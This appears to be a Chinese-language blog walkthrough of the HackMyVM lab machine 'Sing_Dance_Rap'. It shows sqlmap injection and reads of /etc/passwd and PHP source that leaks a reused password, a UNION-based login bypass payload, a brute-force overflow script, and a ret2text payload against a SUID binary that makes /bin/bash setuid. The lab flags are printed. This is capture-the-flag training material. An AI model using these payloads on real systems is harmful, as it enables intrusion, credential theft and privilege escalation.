---
date: 2025-03-25T22:50:10+08:00
title : 'HackMyVM-Sing_Dance_Rap'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -p- 192.168.31.13 --min-rate 10000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-25 10:50 EDT
RTTVAR has grown to over 2.3 seconds, decreasing to 2.0
RTTVAR has grown to over 2.3 seconds, decreasing to 2.0
Nmap scan report for singdancerap (192.168.31.13)
Host is up (7.9s latency).
Not shown: 57427 filtered tcp ports (no-response), 8106 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
MAC Address: 08:00:27:B2:2B:C0 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

$ gobuster dir -u http://192.168.31.13/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html -n -q
/index.html           [Size: 3118]
/news.php             [Size: 1301]


$ sqlmap -r sqltest --level 5
...
[10:57:58] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
[10:57:58] [INFO] 'ORDER BY' technique appears to be usable. This should reduce the time needed to find the right number of query columns. Automatically extending the range for current UNION query injection technique test
[10:57:58] [INFO] target URL appears to have 3 columns in query
[10:57:59] [INFO] GET parameter 'title' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
GET parameter 'title' is vulnerable. Do you want to keep testing the others (if any)? [y/N]

sqlmap identified the following injection point(s) with a total of 66 HTTP(s) requests:
---
Parameter: title (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: title=sing' AND 1511=1511-- HhaV

    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: title=sing' AND (SELECT 6253 FROM (SELECT(SLEEP(5)))TFAJ)-- tKjP

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: title=sing' UNION ALL SELECT NULL,CONCAT(0x7176767071,0x486b5a717972487a55474b54627a746f48426166486c455a7641706651417567426641556d426377,0x7162717871),NULL-- -
---
[10:58:22] [INFO] the back-end DBMS is MySQL
web server operating system: Linux Debian
web application technology: Apache 2.4.59
back-end DBMS: MySQL >= 5.0.12 (MariaDB fork)
[10:58:22] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.31.13'

[*] ending @ 10:58:22 /2025-03-25/
```

试了试上传文件和命令执行，都不可以，路径不明确，但是可以任意读取

```text
$ sqlmap -r sqltest --level 5 --batch --file-read "/etc/passwd" -v 2
$ cat /home/dingtom/.local/share/sqlmap/output/192.168.31.13/files/_etc_passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
_rpc:x:106:65534::/run/rpcbind:/usr/sbin/nologin
statd:x:107:65534::/var/lib/nfs:/usr/sbin/nologin
tftp:x:108:112:tftp daemon,,,:/srv/tftp:/usr/sbin/nologin
mysql:x:110:115:MySQL Server,,,:/nonexistent:/bin/false
he110wor1d:x:1001:1001::/home/he110wor1d:/bin/bash

$ sqlmap -r sqltest --level 5 -D news_db -T users -C id,username,password --dump --batch
...
[2 entries]
+----+----------+-----------+
| id | username | password  |
+----+----------+-----------+
| 1  | user1    | password1 |
| 2  | user2    | password2 |
+----+----------+-----------+

[05:41:46] [INFO] table 'news_db.users' dumped to CSV file '/home/dingtom/.local/share/sqlmap/output/192.168.31.13/dump/news_db/users.csv'
[05:41:46] [INFO] fetched data logged to text files under '/home/dingtom/.local/share/sqlmap/output/192.168.31.13'

[*] ending @ 05:41:46 /2025-03-26/

$ sqlmap -r sqltest --level 5 --batch --file-read "/etc/apache2/apache2.conf"
$ cat /home/dingtom/.local/share/sqlmap/output/192.168.31.13/files/_etc_apache2_apache2.conf
# This is the main Apache server configuration file.  It contains the
# configuration directives that give the server its instructions.
# See http://httpd.apache.org/docs/2.4/ for detailed information about
# the directives and /usr/share/doc/apache2/README.Debian about Debian specific
# hints.
#
#
# Summary of how the Apache 2 configuration works in Debian:
# The Apache 2 web server configuration in Debian is quite different to
# upstream's suggested way to configure the web server. This is because Debian's
# default Apache2 installation attempts to make adding and removing modules,
# virtual hosts, and extra configuration directives as flexible as possible, in
# order to make automating the changes and administering the server as easy as
# possible.

# It is split into several files forming the configuration hierarchy outlined
# below, all located in the /etc/apache2/ directory:
#
#       /etc/apache2/
#       |-- apache2.conf
#       |       `--  ports.conf
#       |-- mods-enabled
#       |       |-- *.load
#       |       `-- *.conf
#       |-- conf-enabled
#       |       `-- *.conf
#       `-- sites-enabled
#               `-- *.conf
#
#
# * apache2.conf is the main configuration file (this file). It puts the pieces
#   together by including all remaining configuration files when starting up the
#   web server.
#
# * ports.conf is always included from the main configuration file. It is
#   supposed to determine listening ports for incoming connections which can be
#   customized anytime.
#
# * Configuration files in the mods-enabled/, conf-enabled/ and sites-enabled/
#   directories contain particular configuration snippets which manage modules,
#   global configuration fragments, or virtual host configurations,
#   respectively.
#
#   They are activated by symlinking available configuration files from their
#   respective *-available/ counterparts. These should be managed by using our
#   helpers a2enmod/a2dismod, a2ensite/a2dissite and a2enconf/a2disconf. See
#   their respective man pages for detailed information.
#
# * The binary is called apache2. Due to the use of environment variables, in
#   the default configuration, apache2 needs to be started/stopped with
#   /etc/init.d/apache2 or apache2ctl. Calling /usr/bin/apache2 directly will not
#   work with the default configuration.


# Global configuration
#

#
# ServerRoot: The top of the directory tree under which the server's
# configuration, error, and log files are kept.
#
# NOTE!  If you intend to place this on an NFS (or otherwise network)
# mounted filesystem then please read the Mutex documentation (available
# at <URL:http://httpd.apache.org/docs/2.4/mod/core.html#mutex>);
# you will save yourself a lot of trouble.
#
# Do NOT add a slash at the end of the directory path.
#
#ServerRoot "/etc/apache2"

#
# The accept serialization lock file MUST BE STORED ON A LOCAL DISK.
#
#Mutex file:${APACHE_LOCK_DIR} default

#
# The directory where shm and other runtime files will be stored.
#

DefaultRuntimeDir ${APACHE_RUN_DIR}

#
# PidFile: The file in which the server should record its process
# identification number when it starts.
# This needs to be set in /etc/apache2/envvars
#
PidFile ${APACHE_PID_FILE}

#
# Timeout: The number of seconds before receives and sends time out.
#
Timeout 300

#
# KeepAlive: Whether or not to allow persistent connections (more than
# one request per connection). Set to "Off" to deactivate.
#
KeepAlive On

#
# MaxKeepAliveRequests: The maximum number of requests to allow
# during a persistent connection. Set to 0 to allow an unlimited amount.
# We recommend you leave this number high, for maximum performance.
#
MaxKeepAliveRequests 100

#
# KeepAliveTimeout: Number of seconds to wait for the next request from the
# same client on the same connection.
#
KeepAliveTimeout 5


# These need to be set in /etc/apache2/envvars
User ${APACHE_RUN_USER}
Group ${APACHE_RUN_GROUP}

#
# HostnameLookups: Log the names of clients or just their IP addresses
# e.g., www.apache.org (on) or 204.62.129.132 (off).
# The default is off because it'd be overall better for the net if people
# had to knowingly turn this feature on, since enabling it means that
# each client request will result in AT LEAST one lookup request to the
# nameserver.
#
HostnameLookups Off

# ErrorLog: The location of the error log file.
# If you do not specify an ErrorLog directive within a <VirtualHost>
# container, error messages relating to that virtual host will be
# logged here.  If you *do* define an error logfile for a <VirtualHost>
# container, that host's errors will be logged there and not here.
#
ErrorLog ${APACHE_LOG_DIR}/error.log

#
# LogLevel: Control the severity of messages logged to the error_log.
# Available values: trace8, ..., trace1, debug, info, notice, warn,
# error, crit, alert, emerg.
# It is also possible to configure the log level for particular modules, e.g.
# "LogLevel info ssl:warn"
#
LogLevel warn

# Include module configuration:
IncludeOptional mods-enabled/*.load
IncludeOptional mods-enabled/*.conf

# Include list of ports to listen on
Include ports.conf


# Sets the default security model of the Apache2 HTTPD server. It does
# not allow access to the root filesystem outside of /usr/share and /var/www.
# The former is used by web applications packaged in Debian,
# the latter may be used for local directories served by the web server. If
# your system is serving content from a sub-directory in /srv you must allow
# access here, or in any related virtual host.
<Directory />
        Options FollowSymLinks
        AllowOverride None
        Require all denied
</Directory>

<Directory /usr/share>
        AllowOverride None
        Require all granted
</Directory>

<Directory /var/www/he110wor1d/>
        Options -Indexes
        AllowOverride None
        Require all granted
</Directory>

<VirtualHost *:80>
    DocumentRoot /var/www/he110wor1d
    <Directory /var/www/he110wor1d>
        Options -Indexes
        AllowOverride None
        Require all granted
    </Directory>

    <FilesMatch \.php$>
        SetHandler application/x-httpd-php
    </FilesMatch>

   ErrorLog ${APACHE_LOG_DIR}/xxx_error.log
   CustomLog ${APACHE_LOG_DIR}/xxx_access.log combined
</VirtualHost>



# AccessFileName: The name of the file to look for in each directory
# for additional configuration directives.  See also the AllowOverride
# directive.
#
AccessFileName .htaccess

#
# The following lines prevent .htaccess and .htpasswd files from being
# viewed by Web clients.
#
<FilesMatch "^\.ht">
        Require all denied
</FilesMatch>


#
# The following directives define some format nicknames for use with
# a CustomLog directive.
#
# These deviate from the Common Log Format definitions in that they use %O
# (the actual bytes sent including headers) instead of %b (the size of the
# requested file), because the latter makes it impossible to detect partial
# requests.
#
# Note that the use of %{X-Forwarded-For}i instead of %h is not recommended.
# Use mod_remoteip instead.
#
LogFormat "%v:%p %h %l %u %t \"%r\" %>s %O \"%{Referer}i\" \"%{User-Agent}i\"" vhost_combined
LogFormat "%h %l %u %t \"%r\" %>s %O \"%{Referer}i\" \"%{User-Agent}i\"" combined
LogFormat "%h %l %u %t \"%r\" %>s %O" common
LogFormat "%{Referer}i -> %U" referer
LogFormat "%{User-agent}i" agent

# Include of directories ignores editors' and dpkg's backup files,
# see README.Debian for details.

# Include generic snippets of statements
IncludeOptional conf-enabled/*.conf

# Include the virtual host configurations:
IncludeOptional sites-enabled/*.conf

# vim: syntax=apache ts=4 sw=4 sts=4 sr noet
```

可知网站根目录 /var/www/he110wor1d

```text
$ gobuster dir -u http://192.168.31.13/littlesecrets/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,txt -t 100
/login.php

$ cat /home/dingtom/.local/share/sqlmap/output/192.168.31.13/files/_var_www_he110wor1d_littlesecrets_login.php
<?php
// Database connection
$servername = "localhost";
$username = "root";
$password = "i_love_sing_dance_rap";
$dbname = "news_db";

$conn = new mysqli($servername, $username, $password, $dbname);

if ($conn->connect_error) {
    die("Connection failed: " . $conn->connect_error);
}

$login_error = "";

if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = $_POST['username'];
    $password = $_POST['password'];

    $sql = "SELECT id, username, password FROM users where username='$username'";
    $result = $conn->query($sql);
    if ($result->num_rows > 0) {
        $row = $result->fetch_assoc();
        if ($password === $row['password']) {
            session_start();
            $_SESSION['user_id'] = $row['id'];
            $_SESSION['username'] = $row['username'];
            header("Location: manager.php");
            exit();
        } else {
            $login_error = "Invalid username or password.";
        }
    } else {
        $login_error = "Invalid username or password.";
    }
}
$conn->close();

?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .login-container {
            background-color: #fff;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 2px 10px rgba(0, 0, 0, 0.1);
            width: 300px;
            text-align: center;
        }
        .login-container h2 {
            margin-bottom: 20px;
            color: #333;
        }
        .login-container input[type="text"],
        .login-container input[type="password"] {
            width: 100%;
            padding: 10px;
            margin-bottom: 15px;
            border: 1px solid #ccc;
            border-radius: 5px;
            font-size: 16px;
        }
        .login-container input[type="submit"] {
            width: 100%;
            padding: 10px;
            background-color: #007BFF;
            color: #fff;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
        }
        .login-container input[type="submit"]:hover {
            background-color: #0056b3;
        }
        .login-container .error {
            color: #ff0000;
            margin-bottom: 15px;
        }
    </style>
</head>
<body>
    <div class="login-container">
        <h2>Login</h2>
        <?php if (!empty($login_error)): ?>
            <div class="error"><?php echo $login_error; ?></div>
        <?php endif; ?>
        <form action="login.php" method="POST">
            <input type="text" name="username" placeholder="Username" required>
            <input type="password" name="password" placeholder="Password" required>
            <input type="submit" value="Login">
        </form>
    </div>
</body>
</html>
```

发现数据库账号密码

```text
$ ssh he110wor1d@192.168.31.13
he110wor1d@192.168.31.13: Permission denied (publickey).

$ cat /home/dingtom/.local/share/sqlmap/output/192.168.31.13/files/_var_www_he110wor1d_littlesecrets_manager.php
<?php
session_start();

if (!isset($_SESSION['username'])) {
            header("Location: login.php");
            exit();
}

if ($_SESSION['username'] !== 'he110wor1d_admin') {
            die("Access Denied. You do not have permission to access this page.");
}

$command_output = '';

if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['command'])) {
            $command = $_POST['command'];
                $command_output = shell_exec($command);
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Manager Panel</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
        }
        .manager-container {
            background-color: #fff;
            padding: 20px;
            border-radius: 8px;
            box-shadow: 0 2px 10px rgba(0, 0, 0, 0.1);
            width: 600px;
            text-align: center;
        }
        .manager-container h2 {
            margin-bottom: 20px;
            color: #333;
        }
        .manager-container input[type="text"] {
            width: 100%;
            padding: 10px;
            margin-bottom: 15px;
            border: 1px solid #ccc;
            border-radius: 5px;
            font-size: 16px;
        }
        .manager-container input[type="submit"] {
            width: 100%;
            padding: 10px;
            background-color: #007BFF;
            color: #fff;
            border: none;
            border-radius: 5px;
            font-size: 16px;
            cursor: pointer;
        }
        .manager-container input[type="submit"]:hover {
            background-color: #0056b3;
        }
        .manager-container .output {
            background-color: #f9f9f9;
            padding: 10px;
            border: 1px solid #ccc;
            border-radius: 5px;
            margin-top: 20px;
            text-align: left;
            font-family: monospace;
            white-space: pre-wrap;
            word-wrap: break-word;
        }
    </style>
</head>
<body>
    <div class="manager-container">
        <h2>Manager Panel</h2>
        <form action="manager.php" method="POST">
            <input type="text" name="command" placeholder="Enter command" required>
            <input type="submit" value="Execute">
        </form>
        <?php if (!empty($command_output)): ?>
            <div class="output">
                <h3>Command Output:</h3>
                <pre><?php echo htmlspecialchars($command_output); ?></pre>
            </div>
        <?php endif; ?>
    </div>
</body>
</html>
```

我们可以看到 login.php 也有 sql 注入，我们尝试进行登录

```text
payload:
xxx 'union select 1,'he110wor1d_admin','xxx
xxx



(remote) www-data@singdancerap:/var/www/he110wor1d/littlesecrets$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@singdancerap:/var/www/he110wor1d/littlesecrets$ su he110wor1d
Password: i_love_sing_dance_rap
he110wor1d@singdancerap:/var/www/he110wor1d/littlesecrets$ id
uid=1001(he110wor1d) gid=1001(he110wor1d) groups=1001(he110wor1d)

he110wor1d@singdancerap:~$ cat user.txt
#SQL injection can not only retrieve data but also forge it.

User flag:107883ee-f5e4-11ef-8542-005056207011

he110wor1d@singdancerap:~/thekey2root$ ls -la
total 24
drwxr-x--- 2 he110wor1d he110wor1d  4096 Mar  3 04:21 .
drwxr-x--- 5 he110wor1d he110wor1d  4096 Mar 26 07:05 ..
-rwsr-sr-x 1 root       root       15472 Mar  1 00:23 thekey2root
```

24 bytes 大小，有溢出

```text
$ file /mnt/dingtom/shares/temp/thekey2root
/mnt/dingtom/shares/temp/thekey2root: ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=3902296366fae4694e04363befc5aa43de900fa8, not stripped

$ echo `msf-pattern_create -l 24` | ./thekey2root
input something:
thanks for your input

$ echo `msf-pattern_create -l 25` | ./thekey2root
input something:
```

起始地址 0x08049213, 未开启 PIE

这里借鉴大佬思路，直接爆破

```text
$ cat exp.sh
a=a
padding=''
payload='\x13\x92\x04\x08'
for i in $(seq 1 40)
do
        echo $i
        padding=${padding}${a}
        echo -e "${padding}${payload}" | ./thekey2root
done


$ bash exp.sh
...
31
input something:
```

exp.sh: 第 4 行： 9362 已完成               echo -e "${padding}${payload}"

9363 段错误               | ./thekey2root

```text
32
input something:
Hey,bro! What are you looking for?
...
```

一般我们进行栈溢出获取 shell 的方式有 ret2shellcode, ret2libc, ret2syscall, ret2text 4种方式

首先看能否ret2shellcode

```text
$ readelf -S thekey2root | grep -E 'WAX|WAX'
$ readelf -l thekey2root | grep -E 'WAX|WAX'
```

再看 ret2libc, ret2libc 利用的前提是需要泄露 libc 地址,这就得用到输出函数,但是程序种没有printf或

put等输出函数,所以也无法利用 ret2libc.

再考虑 ret2syscall ,要利用 ret2syscall,我们需要程序中存在 int 0x80 ,我们用 objdump 查找一下发现没有,所以也无法来利用 ret2syscall

```text
$ objdump -d thekey2root | grep int
```

那么剩下我们只剩下 ret2text 可以尝试了,基于返回时编程的思想,我们可以在上面触发 sing_dance_rap 后在栈上布置 call system 的地址,这样就可继续执行 system ,但是参数

呢,是否要寻找 /bin/sh 或者 /bin/bash 的地址呢?

```text
$ objdump -s -j .rodata thekey2root | grep 'sh'
```

thekey2root：     文件格式 elf32-i386

```text
Contents of section .rodata:
 804a000 03000000 01000200 6563686f 2027696e  ........echo 'in
 804a010 70757420 736f6d65 7468696e 673a2700  put something:'.
 804a020 6563686f 20277468 616e6b73 20666f72  echo 'thanks for
 804a030 20796f75 7220696e 70757427 00257300   your input'.%s.
 804a040 6563686f 20274865 792c6272 6f212057  echo 'Hey,bro! W
 804a050 68617420 61726520 796f7520 6c6f6f6b  hat are you look
 804a060 696e6720 666f723f 2700               ing for?'.
```

s 的 地址 是 0x804a0101,这里选 s 的原因是后面有 0x00 结束符号

payload 构造

```text
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA + sing_dance_rap_addr + call_system_addr + a_addr

\x13\x92\x04\x08\x49\x92\x04\x08\x3e\xa0\x04\x08

he110wor1d@singdancerap:~/thekey2root$ echo 'chmod +s /bin/bash' > s
he110wor1d@singdancerap:~/thekey2root$ chmod +x s
he110wor1d@singdancerap:~/thekey2root$ export PATH=.:$PATH

he110wor1d@singdancerap:~/thekey2root$ echo -e 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x13\x92\x04\x08\x49\x92\x04\x08\x3e\xa0\x04\x08' | ./thekey2root
input something:
Hey,bro! What are you looking for?
Segmentation fault
he110wor1d@singdancerap:~/thekey2root$ ls -al /bin/bash
-rwsr-sr-x 1 root root 1302248 Apr 17  2019 /bin/bash

bash-5.0# id
uid=1001(he110wor1d) gid=1001(he110wor1d) euid=0(root) egid=0(root) groups=0(root),1001(he110wor1d)

bash-5.0# cat root.txt
#During the process of PWN, the execution of the system function does not necessarily have to be bash.

root flag:943ac8c9-f696-11ef-8bd4-005056207011
```

原页链接（显示文字与地址不同）

```text
file://$%7bAPACHE_LOCK_DIR%7d
http://www.apache.org
```
